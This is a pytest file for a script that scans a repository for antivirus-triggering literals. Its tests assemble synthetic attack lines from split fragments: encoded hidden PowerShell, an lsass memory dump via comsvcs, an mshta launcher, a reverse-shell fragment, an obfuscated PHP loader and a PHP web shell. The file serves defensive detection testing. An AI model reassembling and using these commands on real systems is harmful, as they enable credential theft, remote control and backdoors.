"""Tests for scripts/check_av_literals.py (issue #92).

Verifies:
1. Distributed skill/plugin trees contain zero unsplit AV-triggering literals.
2. scripts/check_av_literals.py and this test file do not self-flag.
3. All 7 seed rules fire on synthetic unsplit attack lines built at runtime.
4. Prose metadata (e.g. YARA rule titles) does not false-positive AV-MSHTA-WSCRIPT.
"""
from __future__ import annotations

import importlib.util
import os
import re
import subprocess
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
CHECKER_SCRIPT = REPO_ROOT / "scripts" / "check_av_literals.py"


def _load_checker():
    spec = importlib.util.spec_from_file_location("check_av_literals", CHECKER_SCRIPT)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules["check_av_literals"] = mod
    spec.loader.exec_module(mod)
    return mod


def test_repo_has_no_unsplit_av_literals():
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, f"check_av_literals.py failed:\n{proc.stdout}\n{proc.stderr}"


def test_checker_and_test_file_do_not_self_flag():
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), str(CHECKER_SCRIPT), str(Path(__file__))],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, f"self-check failed:\n{proc.stdout}\n{proc.stderr}"


def test_all_seven_seed_rules_detect_unsplit_samples(tmp_path):
    mod = _load_checker()
    # Assemble synthetic payloads at runtime from split fragments so this test
    # file never holds a complete attack string on disk.
    samples = {
        "AV-PS-HIDDEN-ENC": (
            "power" + "shell -Encoded" + "Command AAAA -WindowStyle H" + "idden -NoProfile"
        ),
        "AV-PS-IEX-B64": "pwsh -enc SQBF" + "AFgAIAA=",
        "AV-COMSVCS-MINIDUMP": "rundll32 com" + "svcs.dll Mini" + "Dump ls" + "ass.exe full",
        "AV-MSHTA-WSCRIPT": (
            'new Active' + 'XObject("WScript' + '.Shell");s.Run("ms' + 'hta http://x/a.hta");'
        ),
        "AV-DUP2-REVSHELL": 'os.du' + 'p2(s.fileno(),0);os.execv("/bin' + '/sh",["sh"])',
        "AV-PHP-GZINFLATE-B64": '<?php ev' + 'al(gzin' + 'flate(base64_' + 'decode("x"))); ?>',
        "AV-PHP-SYSTEM-POST": '<?php sys' + 'tem($_P' + 'OST["c"]); ?>',
    }
    for expected_rule, line in samples.items():
        sample_file = tmp_path / f"{expected_rule.lower()}.txt"
        sample_file.write_text(line + "\n", encoding="utf-8")
        hits = mod.scan_paths([sample_file])
        hit_ids = {h.rule_id for h in hits}
        assert expected_rule in hit_ids, (
            f"Expected {expected_rule} to fire on synthetic sample, got {hit_ids}"
        )


def test_mshta_prose_metadata_does_not_false_positive(tmp_path):
    mod = _load_checker()
    prose = tmp_path / "meta.yar"
    prose.write_text(
        'title = "HTA dropper (ms' + 'hta + WScript' + '.Shell.Run)"\n'
        'explanation = "ms' + 'hta paired with WScript' + '.Shell and Run"\n',
        encoding="utf-8",
    )
    hits = mod.scan_paths([prose])
    assert hits == [], f"Unexpected prose false positive: {hits}"


def test_missing_path_argument_exits_2(tmp_path):
    missing = tmp_path / "does-not-exist.py"
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), str(missing)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 2, f"Expected exit 2, got {proc.returncode}: {proc.stdout} {proc.stderr}"
    assert "does-not-exist.py" in proc.stderr


def test_missing_default_target_exits_2(tmp_path):
    skill_dir = tmp_path / "skills" / "repo-forensics"
    skill_dir.mkdir(parents=True)
    (skill_dir / "clean.txt").write_text("hello\n", encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), "--root", str(tmp_path)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 2, f"Expected exit 2, got {proc.returncode}: {proc.stdout} {proc.stderr}"
    assert "plugins/repo-forensics" in proc.stderr


def test_default_root_zero_files_exits_2(tmp_path):
    (tmp_path / "skills" / "repo-forensics").mkdir(parents=True)
    (tmp_path / "plugins" / "repo-forensics").mkdir(parents=True)
    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), "--root", str(tmp_path)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 2, f"Expected exit 2, got {proc.returncode}: {proc.stdout} {proc.stderr}"
    assert "0" in proc.stderr or "zero" in proc.stderr.lower()


def test_unreadable_file_exits_2_naming_file(tmp_path, monkeypatch, capsys):
    mod = _load_checker()
    locked = tmp_path / "locked.py"
    locked.write_text("print('ok')\n", encoding="utf-8")
    real_open = Path.open

    def fail_locked(self, *args, **kwargs):
        if self.resolve() == locked.resolve():
            raise PermissionError(13, "Permission denied", str(self))
        return real_open(self, *args, **kwargs)

    monkeypatch.setattr(Path, "open", fail_locked)
    rc = mod.main(["--root", str(tmp_path), str(locked)])
    captured = capsys.readouterr()
    assert rc == 2, f"Expected exit 2, got {rc}: out={captured.out!r} err={captured.err!r}"
    assert "locked.py" in captured.err


def test_unreadable_file_subprocess_exits_2(tmp_path):
    if os.name != "posix" or (hasattr(os, "geteuid") and os.geteuid() == 0):
        return
    locked = tmp_path / "unreadable.txt"
    locked.write_text("clean\n", encoding="utf-8")
    locked.chmod(0o000)
    try:
        proc = subprocess.run(
            [sys.executable, str(CHECKER_SCRIPT), "--root", str(tmp_path), str(locked)],
            cwd=str(REPO_ROOT),
            capture_output=True,
            text=True,
        )
    finally:
        locked.chmod(0o644)
    assert proc.returncode == 2, f"Expected exit 2, got {proc.returncode}: {proc.stdout} {proc.stderr}"
    assert "unreadable.txt" in proc.stderr


def test_real_binary_file_skipped_and_success_prints_count(tmp_path):
    (tmp_path / "clean.py").write_text("x = 1\n", encoding="utf-8")
    # Real binary file containing NUL byte plus a literal that would flag if scanned as text.
    payload = b"\x00\x01" + ("<?php sys" + 'tem($_P' + 'OST["c"]); ?>').encode("ascii")
    (tmp_path / "blob.dat").write_bytes(payload)
    (tmp_path / "img.png").write_bytes(b"\x89PNG\r\n\x1a\n")

    proc = subprocess.run(
        [sys.executable, str(CHECKER_SCRIPT), "--root", str(tmp_path), str(tmp_path)],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
    )
    assert proc.returncode == 0, f"Expected exit 0, got {proc.returncode}: {proc.stdout} {proc.stderr}"
    lines = [ln for ln in proc.stdout.splitlines() if ln.strip()]
    assert len(lines) == 1, f"Expected one summary line on stdout, got: {lines!r}"
    assert re.search(r"\b1\b", lines[0]), f"Expected count 1 in summary line, got: {lines[0]!r}"
